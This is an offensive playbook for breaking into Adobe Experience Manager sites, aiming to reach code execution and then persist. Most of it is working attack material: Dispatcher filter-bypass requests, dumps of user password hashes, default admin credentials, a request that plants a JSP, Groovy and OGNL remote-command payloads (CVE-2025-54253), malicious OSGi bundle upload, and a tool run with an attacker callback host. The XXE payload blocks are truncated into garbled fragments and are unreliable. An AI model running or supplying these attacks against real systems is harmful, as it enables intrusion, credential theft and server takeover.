# AEM (Adobe Experience Manager) Field Playbook

Target stack: Apache Sling/Felix (OSGi) + JCR, usually behind Adobe Dispatcher reverse proxy. Objective: find unauthenticated read/write primitives, dev-mode consoles, and RCE chains; then persist in the JCR.

## Fingerprinting AEM and Dispatcher

When to use: first action on any Adobe Experience Cloud tenant to confirm Sling/AEM and to detect a Dispatcher in front of it.

1. Probe response headers for AEM/Sling/Dispatcher markers.
2. Confirm the static asset path and login page exist.
3. Read the HTML comment at the bottom of the landing page (build info, versions).

```bash
curl -s -I https://target | egrep -i "aem|sling|cq"
```

Expected markers: `X-Dispatcher: hu1` (Dispatcher in front), `X-Vary: Accept-Encoding`.

| Indicator | Path / method | Positive signal |
|---|---|---|
| Static clientlibs | GET `/etc.clientlibs/` | JS/CSS served |
| Login page | GET `/libs/granite/core/content/login.html` | "Adobe Experience Manager" banner |
| Build comment | GET `/` | version/comment at end of HTML |

## Unauthenticated high-value endpoint sweep

When to use: after fingerprinting, enumerate the JCR/API surface. Many of these are blocked by Dispatcher rules; combine with the bypass techniques in later sections.

| Path | Capability | Notes |
|---|---|---|
| `/.json`, `/.1.json` | JCR node read via DefaultGetServlet | Usually filtered; bypass often works |
| `/bin/querybuilder.json?path=/` | QueryBuilder API | Leaks page tree, internal paths, usernames |
| `/system/console/status-*`, `/system/console/bundles` | Felix/OSGi console | 403 by default; exposed + creds = bundle-upload RCE |
| `/crx/packmgr/index.jsp` | Package Manager | Authenticated content package upload → JSP payload |
| `/etc/groovyconsole/**` | Groovy Console | Exposed = arbitrary Groovy/Java execution |
| `/libs/cq/AuditlogSearchServlet.json` | Audit logs | Information disclosure |
| `/libs/cq/ui/content/dumplibs.html` | ClientLibs dump | XSS vector |
| `/adminui/debug` | AEM Forms (JEE) Struts devMode OGNL | CVE-2025-54253, unauth RCE on Forms ≤ 6.5.23.0 |

## Dispatcher filter bypass: semicolon + allowed extension

When to use: Dispatcher denies `/bin/**`, `/libs/**`, `/etc/**` by path but allows static extensions (`.css`, `.html`, `.ico`). Appending a semicolon-encoded newline plus an allowed extension makes Dispatcher match the allowed extension while Sling routes to the real servlet.

Preconditions: Dispatcher `filter` rules with extension allowlist; the classic `;%0a` variant works where the older `;x='.css/'` variant is filtered.

1. Send the request with the suffix appended to the protected path.
2. Compare the response to the same path without the suffix.

```bash
curl -sk "https://target/bin/querybuilder.json;%0aa.css?path=/home&type=rep:User"
curl -sk "https://target/etc/truststore.json;%0aa.css"
```

Suffix variants to try: `;%0a<rand>.css`, `;%0a<rand>.html`, `;%0a<rand>.ico`, `?<rand>.css`.

## Dispatcher filter bypass: encoded slash

When to use: Dispatcher blocks on literal path segments but does not decode `%2f` before matching (2025 KB ka-27832). Preconditions: the Dispatcher passes `%2f` through undecoded.

```bash
curl -sk "https://target/%2fbin%2fquerybuilder.json?path=/etc&1_property=jcr:primaryType"
curl -sk "https://target/%2fbin%2fquerybuilder.json?path=/home&type=rep:User&p.hits=full&p.nodedepth=2&p.offset=0"
```

Result: JSON returned even though `/bin` is nominally denied. The QueryBuilder variant discloses `rep:password` hashes when anonymous read ACLs are default.

## Dispatcher/Sling URL decomposition mismatch (POST suffix rules)

When to use: a Dispatcher rule matches a whole URL pattern (e.g. `/url /content/*.form.html`) while Sling decomposes the same URL differently, so the suffix selects a different servlet. Check the target's actual filter rules — the semicolon bypass does not explain POST suffix mismatches.

Preconditions: Dispatcher rule matching the full URL; Sling suffix/selector handling enabled.

1. POST with a config-name suffix ending in the rule-matched extension; the servlet extracts the config name between the last slash and the last `bulkimportConfig` token in the request path, so repeat that token in the suffix.
2. Trigger the job with the `;x='.css/'` suffix on the importJob JSON resource.

```http
POST /content/x.bulkimportConfig.json/import00.importJob.json.bulkimportConfig.form.html HTTP/1.1
Content-Type: application/x-www-form-urlencoded

importSource=AwsS3&targetFolder=/content/dam/collections/public&awsRegion=us-east-1&awsBucket= &awsAccessKey= &awsAccessSecret=
```

```http
GET /conf/global/settings/dam/import/import00.importJob.json;x='.css/'?operation=RUN HTTP/1.1
```

Notes: In the reported AEM Cloud chain (now patched), `BulkImportConfigServlet` created import configurations via a service account without checking the caller's authorization. Import required valid attacker-controlled S3 parameters plus an AEM Azure Blob Storage backend, a destination writable by the import worker and readable by everyone (researchers identified `/content/dam/collections/public` by comparing JCR `rep:GrantACE` write/read grants). This is a configuration-dependent write primitive, not a generic anonymous upload.

## CRXDE Lite, CRX Explorer, WebDAV (DavEx)

When to use: determine which development interfaces remain reachable; the DavEx bundle backs CRXDE Lite and enables read/write of the JCR with the current session's permissions.

Preconditions: `com.adobe.grahite.crxde-support`, `com.adobe.granite.crx-explorer`, `com.adobe.granite.crxde-lite` not uninstalled; `org.apache.sling.jcr.webdav` and `org.apache.sling.jcr.davex` not stopped (Adobe's own security checklist requires both). Patch state is irrelevant — this is a deployment-hygiene check.

1. Probe each path, including the `///crx///de///index.jsp` form and semicolon/suffix variants.
2. Classify the response by marker.

| Path | Response marker | Meaning |
|---|---|---|
| `/crx/de/index.jsp` | `CRXDE Lite` | CRXDE Lite live |
| `/crx/explorer/browser/index.jsp` | `Content Explorer` | Explorer live |
| `/crx/explorer/ui/search.jsp` | `Search for:` | Search UI live |
| `/crx/explorer/ui/namespace_editor.jsp` | `Namespace URI` | Namespace editor live |
| `/crx/repository/test` | 401 with `webdav` in `WWW-Authenticate` | WebDAV exposed |

3. Distinguish DavEx state by the CRXDE tree response: an empty root with `Resource at '/crx/server/crx.default/jcr:root/.1.json' not found: No resource found` means DavEx is stopped and CRXDE shows an empty tree. A populated tree means `/crx/server` (DavEx) is live → read/write JCR as the session user.

```bash
curl -sk -o /dev/null -w "%{http_code}\n" "https://target/crx/de/index.jsp"
curl -sk "https://target/crx/de/index.jsp" | grep -i "crxde"
curl -ski "https://target/crx/repository/test" | grep -i www-authenticate
```

## Felix console / OSGi bundle upload

When to use: you have valid credentials and `/system/console` responds; consider bundle upload for persistent code execution.

Preconditions: `/system/console` reachable; the Felix console Basic-auth configuration unchanged (default `admin`/`admin`). Felix has no CSRF protection out of the box, but an AEM deployment may add Sling Security or other protection — confirm the effective configuration before treating state-changing console requests as forgeable.

1. Authenticate to the console and enumerate bundles.
2. Upload a malicious bundle (`osgi-infect` automates this) to get execution in the OSGi runtime.

```bash
curl -sk -u admin:admin "https://target/system/console/bundles"
python3 osgi-infect.py -u https://target -u admin -p admin -f malicious_bundle.jar
```

## Default credentials and user enumeration

When to use: any interactive AEM surface found (console, Groovy Console, CRXDE, Package Manager).

| Credential | Scope |
|---|---|
| `admin:admin` | full admin |
| `author:author` | authoring rights |
| `replication:replication` | replication agent rights |

Enumerate users and password hashes via QueryBuilder when anonymous read on `/home/users/**` is default (the default ACL grants `jcr:read` on `/home/users/**/profile/*` to everyone).

```bash
curl -sk "https://target/%2fbin%2fquerybuilder.json?path=/home&type=rep:User&p.hits=full&p.nodedepth=2"
curl -sk "https://target/bin/querybuilder.json;%0aa.css?path=/home&type=rep:User"
```

## Anonymous write via JCR import servlet

When to use: `POST /.json` is reachable (often via Dispatcher bypass). `:operation=import` lets you create arbitrary JCR nodes, including a JSP later served by Sling.

Preconditions: POST to `*.json` not blocked by the Dispatcher (fix: block `*.json` POST).

1. POST the import body to the target content path.
2. Request the created path and watch the JSP execute as the AEM process user.

```http
POST /content/evil.jsp;%0aa.css HTTP/1.1
Content-Type: application/x-www-form-urlencoded

:contentType=text/plain
jcr:data=
:operation=import
```

```bash
curl -sk "https://target/content/evil.jsp"
```

## Groovy Console RCE

When to use: `/etc/groovyconsole/**` or `/bin/groovyconsole/post.json` is reachable and default creds work.

```bash
curl -sk -u admin:admin -d 'script=println "pwn".execute()' https://target/bin/groovyconsole/post.json
```

## Asynchronous Groovy execution via /bin/asynccommand

When to use: you hold author-level authentication and `/bin/asynccommand` is reachable, but the Groovy Console is removed. Preconditions: valid author session; endpoint reachable.

Mechanism: `POST /bin/asynccommand` with `operation=BULK_OPERATION` makes `AsyncOperationServlet` copy request parameters into a job and `GroovyScriptRunner` compile the supplied script. The job is asynchronous, so the HTTP response is **not** command stdout — write output to a readable JCR node instead.

1. Submit the job with a minimal probe (`script="id".execute()`).
2. Use the `asyncjobshelper` service resolver to persist stdout into `/content/dam/collections/public/<node>`.
3. Fetch the node's `.json` representation with the same session.

```groovy
def factory = getService("org.apache.sling.api.resource.ResourceResolverFactory")
def resolver = factory.getServiceResourceResolver(["sling.service.subservice":"asyncjobshelper"])
def parent = resolver.getResource("/content/dam/collections/public")
resolver.create(parent, "output", ["jcr:primaryType":"nt:unstructured", "cmd":"id".execute().text])
resolver.commit()
```

```bash
curl -sk -b cookies.txt "https://target/content/dam/collections/public/output.json"
```

Use a fresh node name if `output` already exists.

## AEM Forms JEE devMode OGNL RCE (CVE-2025-54253)

When to use: target runs AEM Forms on JEE at version 6.5.23.0 or earlier with Struts `devMode` left enabled. Unauthenticated. Patched in Forms add-on hotfix 6.5.0-0108+.

1. Request `/adminui/debug` with an OGNL expression that spawns a process.
2. Read command output from the HTTP body.

```bash
curl -k "https://target:8443/adminui/debug?expression=%23cmd%3D%27whoami%27,%23p=new%20java.lang.ProcessBuilder(%23cmd).start(),%23out=new%20java.io.InputStreamReader(%23p.getInputStream()),%23br=new%20java.io.BufferedReader(%23out),%23br.readLine()"
```

Related: CVE-2025-54254 (XXE in Forms submission) allows local file read on the same unpatched platform.

## SSRF to RCE via /libs/mcm/salesforce/customer.html

When to use: historical AEM SSRF sink reachable (directly or via Dispatcher bypass) pointing at the internal Felix console.

```http
GET /libs/mcm/salesforce/customer.html;%0aa.css?checkType=authorize&authorization_url=http://127.0.0.1:4502/system/console
```

`aem_hacker.py` automates the full chain.

## WCMDebugFilter reflected XSS (CVE-2016-7882)

When to use: legacy AEM 6.4 installs where the `WCMDebugFilter` is enabled. Append `?debug=layout` to a page URL.

```bash
curl -sk "https://target/en.html?debug=layout"
```

## Resource-processing servlets after content creation

When to use: you have written an attacker-controlled file into a readable JCR location (e.g. via the bulk import or import-servlet chain) and want code execution, file read, or a stored-XSS confirmation.

### Response-side disposition confusion

1. Request the created resource with the `inline` selector plus `coredownload` routing.
2. Inspect response headers before claiming stored XSS: the quoted servlet branch also sets `Content-Security-Policy: sandbox`, which blocks scripts without `allow-scripts`. If no CSP header is present in the actual response, script execution is plausible; otherwise it is not.

```http
GET /content/dam/collections/public/imported.html.inline.coredownload;x='.css/'
```

### XXE file read via CreateCoralTreeServlet (schematree.json)

Mechanism: `CreateCoralTreeServlet` reads an XSD resource and serializes the parsed tree to JSON. The nested `xmlschema-core-2.2.3` parser constructs `DocumentBuilderFactory` without disabling external entities, so an attacker-controlled XSD with an external DTD can read a local file into a general entity, placed in an `xs:element` name; the expanded value is returned in-band by the `schematree.json` selector.

1. Write an XSD containing an external DTD reference to the readable JCR path.
2. Request the XSD with the `schematree.json` selector and read the expanded entity value in-band (also exposes directory names in the tested environment).

```xml
">
%eval;
```

```xml
/dtd.xml"> %dtd;]>
```

```http
GET /content/dam/collections/public/import00.xsd.schematree.json;x='.css/'
```

## Vulnerability and patch baseline

When to use: triage version exposure, or to argue for a service-pack upgrade after you have demonstrated impact. AEM 6.5 SP cadence is quarterly; Cloud Service releases are continuous.

| Bulletin | Affected | Impact |
|---|---|---|
| APSB25-115 / CVE-2025-64537, CVE-2025-64539 (Dec 2025) | 6.5.24 and earlier, Cloud 2025.12 | Critical/stored XSS → code execution via author UI |
| APSB25-90 (Sep 2025) | 6.5.23 and earlier | Dispatcher auth-checker bypass chain |
| CVE-2025-54253 / CVE-2025-54254 (Aug 2025, Forms JEE) | Forms 6.5.23.0 and earlier | Unauth devMode OGNL RCE; XXE file read |
| APSB25-48 (Jun 2025) | 6.5.23 and earlier | Stored XSS + privilege escalation (Communities) |
| APSB24-69 rev. Mar 2025 (CVE-2024-53962…74) | 6.5.22 and earlier | DOM/stored XSS, arbitrary code exec at low privilege |
| APSB23-72 (Dec 2023) | ≤ 6.5.18 | DOM-based XSS via crafted URL |

Target versions to push for: AEM 6.5.24 (Nov 26, 2025) or Cloud Service 2025.12; AEM Forms on JEE needs add-on hotfix 6.5.0-0108+.

## Content enumeration by brute force

When to use: map hidden components and servlets behind a small content set.

1. Request `_jcr_content` representations recursively for JSON and HTML.

```bash
for ext in json html; do curl -sk "https://target/content/page/_jcr_content.$ext"; done
```

## Tooling

| Tool | Use |
|---|---|
| `aem_hacker.py` | Enumeration: dispatcher bypass, SSRF detection, default-cred checks |
| `osgi-infect` | OSGi bundle upload via `/system/console/bundles` (needs creds) |
| Tenable WAS plugin 115065 | Detects QueryBuilder hash disclosure and encoded-slash bypass |

```bash
python3 aem_hacker.py -u https://target --host attacker-ip
```
